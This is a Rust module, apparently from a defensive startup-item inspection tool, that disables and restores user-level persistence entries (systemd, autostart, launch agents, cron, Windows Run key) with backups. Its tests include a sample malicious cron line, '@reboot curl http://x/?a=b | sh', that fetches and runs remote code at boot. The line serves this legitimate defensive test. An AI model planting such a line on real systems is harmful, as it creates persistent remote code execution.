//! Turning startup items off and on again.
//!
//! Only items that belong to the current user are touched, and nothing is deleted: the file (or
//! the crontab line / registry value) is kept in the data directory so it can be put back.

use super::PersistenceItem;
use crate::paths::AppPaths;
use crate::{history, tr};
use anyhow::{bail, Context, Result};
use serde::{Deserialize, Serialize};
use std::path::{Path, PathBuf};
use std::time::Duration;

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct DisabledItem {
    pub id: String,
    pub kind_id: String,
    pub name: String,
    pub location: String,
    pub command: String,
    pub time: String,
    /// Where the original file lives now; `None` for crontab lines and registry values.
    pub backup: Option<PathBuf>,
    pub original: Option<PathBuf>,
    /// The service manager was starting it (systemd).
    pub was_enabled: bool,
}

const FILE_KINDS: &[&str] = &["systemd_user", "autostart_user", "launch_agent_user", "startup_folder"];
const USER_CRON: &str = "crontab -l";
const RUN_KEY: &str = "run_key_user";

pub fn supported(kind: &str, location: &str, name: &str) -> bool {
    !crate::service::is_own(location, name)
        && (FILE_KINDS.contains(&kind) || (kind == "Cron" && location == USER_CRON) || kind == RUN_KEY)
}

fn store_dir(paths: &AppPaths) -> PathBuf {
    paths.data.join("disabled-startup")
}

fn index(paths: &AppPaths) -> PathBuf {
    store_dir(paths).join("index.json")
}

pub fn list(paths: &AppPaths) -> Vec<DisabledItem> {
    std::fs::read(index(paths)).ok().and_then(|b| serde_json::from_slice(&b).ok()).unwrap_or_default()
}

fn save(paths: &AppPaths, items: &[DisabledItem]) -> Result<()> {
    std::fs::create_dir_all(store_dir(paths))?;
    crate::util::write_atomic(&index(paths), &serde_json::to_vec_pretty(items)?).map_err(|e| anyhow::anyhow!("{e}"))
}

pub fn disable(paths: &AppPaths, item: &PersistenceItem) -> Result<DisabledItem> {
    if crate::service::is_own(&item.location, &item.name) {
        bail!(tr!("persistence.err.own_service"));
    }
    if !supported(&item.kind_id, &item.location, &item.name) {
        let system =
            item.kind_id.ends_with("_system") || item.kind_id.ends_with("_machine") || item.kind_id == "launch_daemon";
        bail!(if system {
            tr!("persistence.err.needs_admin", location = item.location)
        } else {
            tr!("persistence.err.not_supported", location = item.location)
        });
    }
    let mut rec = DisabledItem {
        id: uuid::Uuid::new_v4().to_string(),
        kind_id: item.kind_id.clone(),
        name: item.name.clone(),
        location: item.location.clone(),
        command: item.command.clone(),
        time: crate::util::now_rfc3339(),
        backup: None,
        original: None,
        was_enabled: false,
    };
    let mut items = list(paths);
    if item.kind_id == "Cron" {
        let (rest, line) = take_cron_line(&read_crontab()?, &item.name, &item.command)
            .ok_or_else(|| anyhow::anyhow!(tr!("persistence.err.not_found")))?;
        rec.command = line;
        // Remember it first: losing the line would be worse than listing it twice.
        items.push(rec.clone());
        save(paths, &items)?;
        if let Err(e) = write_crontab(paths, &rest) {
            items.pop();
            save(paths, &items)?;
            return Err(e);
        }
    } else if item.kind_id == RUN_KEY {
        items.push(rec.clone());
        save(paths, &items)?;
        if let Err(e) = tool("reg.exe", &["delete", &item.location, "/v", &item.name, "/f"]) {
            items.pop();
            save(paths, &items)?;
            return Err(e);
        }
    } else {
        // The startup folder lists the folder as location and the file as command.
        let original = PathBuf::from(if item.kind_id == "startup_folder" { &item.command } else { &item.location });
        if !original.exists() {
            bail!(tr!("persistence.err.not_found"));
        }
        rec.was_enabled = stop(&item.kind_id, &original);
        std::fs::create_dir_all(store_dir(paths))?;
        let backup = store_dir(paths).join(&rec.id);
        rec.original = Some(original.clone());
        rec.backup = Some(backup.clone());
        items.push(rec.clone());
        save(paths, &items)?;
        if let Err(e) = move_file(&original, &backup) {
            items.pop();
            save(paths, &items)?;
            start(&item.kind_id, &original, rec.was_enabled);
            return Err(e);
        }
        reload(&item.kind_id);
    }
    history::record(paths, "startup_disabled", &rec.name, &rec.location);
    Ok(rec)
}

pub fn enable(paths: &AppPaths, id: &str) -> Result<()> {
    let mut items = list(paths);
    let Some(i) = items.iter().position(|x| x.id == id) else { bail!(tr!("persistence.err.not_found")) };
    let rec = items[i].clone();
    if let (Some(original), Some(backup)) = (&rec.original, &rec.backup) {
        if original.exists() {
            bail!(tr!("persistence.err.exists", location = original.display()));
        }
        if let Some(d) = original.parent() {
            std::fs::create_dir_all(d)?;
        }
        move_file(backup, original)?;
        reload(&rec.kind_id);
        start(&rec.kind_id, original, rec.was_enabled);
    } else if rec.kind_id == "Cron" {
        let mut text = read_crontab()?;
        if !text.is_empty() && !text.ends_with('\n') {
            text.push('\n');
        }
        text.push_str(&rec.command);
        text.push('\n');
        write_crontab(paths, &text)?;
    } else {
        let ty = if rec.command.contains('%') { "REG_EXPAND_SZ" } else { "REG_SZ" };
        tool("reg.exe", &["add", &rec.location, "/v", &rec.name, "/t", ty, "/d", &rec.command, "/f"])?;
    }
    items.remove(i);
    save(paths, &items)?;
    history::record(paths, "startup_enabled", &rec.name, &rec.location);
    Ok(())
}

fn tool(exe: &str, args: &[&str]) -> Result<String> {
    match crate::util::run_cmd(exe, args, Duration::from_secs(15)) {
        Some((0, out, _)) => Ok(out),
        Some((_, _, e)) => bail!(tr!("err.tool_failed", tool = exe, error = e.trim())),
        None => bail!(tr!("err.tool_not_run", tool = exe)),
    }
}

/// Rename, or copy + delete when the data directory is on another file system.
fn move_file(from: &Path, to: &Path) -> Result<()> {
    if std::fs::rename(from, to).is_ok() {
        return Ok(());
    }
    std::fs::copy(from, to).with_context(|| tr!("err.read", path = from.display()))?;
    if let Err(e) = std::fs::remove_file(from) {
        let _ = std::fs::remove_file(to);
        return Err(e).with_context(|| tr!("err.read", path = from.display()));
    }
    Ok(())
}

/// Stop the running instance. Returns whether the service manager was set to start it.
fn stop(kind: &str, file: &Path) -> bool {
    let name = file.file_name().unwrap_or_default().to_string_lossy().into_owned();
    match kind {
        "systemd_user" => {
            let enabled = matches!(
                crate::util::run_cmd("systemctl", &["--user", "is-enabled", &name], Duration::from_secs(10)),
                Some((0, _, _))
            );
            let _ = tool("systemctl", &["--user", "disable", "--now", &name]);
            enabled
        }
        "launch_agent_user" => {
            let _ = tool("/bin/launchctl", &["unload", &file.to_string_lossy()]);
            true
        }
        _ => true,
    }
}

fn start(kind: &str, file: &Path, was_enabled: bool) {
    let name = file.file_name().unwrap_or_default().to_string_lossy().into_owned();
    match kind {
        "systemd_user" if was_enabled => {
            let _ = tool("systemctl", &["--user", "enable", "--now", &name]);
        }
        "launch_agent_user" => {
            let _ = tool("/bin/launchctl", &["load", &file.to_string_lossy()]);
        }
        _ => {}
    }
}

fn reload(kind: &str) {
    if kind == "systemd_user" {
        let _ = tool("systemctl", &["--user", "daemon-reload"]);
    }
}

fn read_crontab() -> Result<String> {
    // Exit code 1 with "no crontab for user" is an empty crontab.
    match crate::util::run_cmd("crontab", &["-l"], Duration::from_secs(5)) {
        Some((0, t, _)) => Ok(t),
        Some((_, _, e)) if e.contains("no crontab") => Ok(String::new()),
        Some((_, _, e)) => bail!(tr!("err.tool_failed", tool = "crontab", error = e.trim())),
        None => bail!(tr!("err.tool_not_run", tool = "crontab")),
    }
}

fn write_crontab(paths: &AppPaths, text: &str) -> Result<()> {
    std::fs::create_dir_all(store_dir(paths))?;
    let tmp = store_dir(paths).join("crontab.new");
    std::fs::write(&tmp, text)?;
    let r = tool("crontab", &[&tmp.to_string_lossy()]);
    let _ = std::fs::remove_file(&tmp);
    r.map(|_| ())
}

/// Crontab text without the matching line, plus that line. `name` is the start of the line.
fn take_cron_line(text: &str, name: &str, command: &str) -> Option<(String, String)> {
    let squeeze = |s: &str| s.split_whitespace().collect::<Vec<_>>().join(" ");
    let mut found = None;
    let mut rest = String::new();
    for l in text.lines() {
        if found.is_none() && l.trim().starts_with(name) && squeeze(l).ends_with(command) {
            found = Some(l.to_string());
            continue;
        }
        rest.push_str(l);
        rest.push('\n');
    }
    Some((rest, found?))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn item(kind: &str, location: &str) -> PersistenceItem {
        PersistenceItem {
            id: "x".into(),
            kind_id: kind.into(),
            kind: kind.into(),
            location: location.into(),
            name: "Evil".into(),
            disabled: false,
            can_disable: true,
            command: "/tmp/evil".into(),
            target: None,
            target_exists: false,
            signature: None,
            findings: vec![],
            score: 0,
            verdict: crate::Verdict::Clean,
        }
    }

    #[test]
    fn autostart_file_goes_away_and_comes_back() {
        let d = tempfile::tempdir().unwrap();
        let paths = AppPaths::at(d.path().join("data")).unwrap();
        let f = d.path().join("evil.desktop");
        std::fs::write(&f, "[Desktop Entry]\nExec=/tmp/evil\n").unwrap();
        let rec = disable(&paths, &item("autostart_user", &f.to_string_lossy())).unwrap();
        assert!(!f.exists());
        assert_eq!(list(&paths).len(), 1);
        enable(&paths, &rec.id).unwrap();
        assert!(std::fs::read_to_string(&f).unwrap().contains("/tmp/evil"));
        assert!(list(&paths).is_empty());
    }

    #[test]
    fn system_items_and_own_service_are_refused() {
        let d = tempfile::tempdir().unwrap();
        let paths = AppPaths::at(d.path().join("data")).unwrap();
        assert!(disable(&paths, &item("systemd_system", "/etc/systemd/system/x.service")).is_err());
        assert!(disable(&paths, &item("systemd_user", "/h/.config/systemd/user/spinehog-agent.service")).is_err());
        assert!(!supported("Cron", "/etc/crontab", "x"));
    }

    #[test]
    fn cron_line_is_cut_out_exactly() {
        let t = "PATH=/bin\n0 5 * * *  /bin/backup\n@reboot curl http://x/?a=b | sh\n";
        let (rest, line) = take_cron_line(t, "@reboot curl http://x/?a=b | sh", "curl http://x/?a=b | sh").unwrap();
        assert_eq!(rest, "PATH=/bin\n0 5 * * *  /bin/backup\n");
        assert_eq!(line, "@reboot curl http://x/?a=b | sh");
        assert!(take_cron_line(t, "nope", "nope").is_none());
        assert!(super::super::is_cron_env("PATH=/bin") && !super::super::is_cron_env("@reboot curl http://x/?a=b"));
    }
}
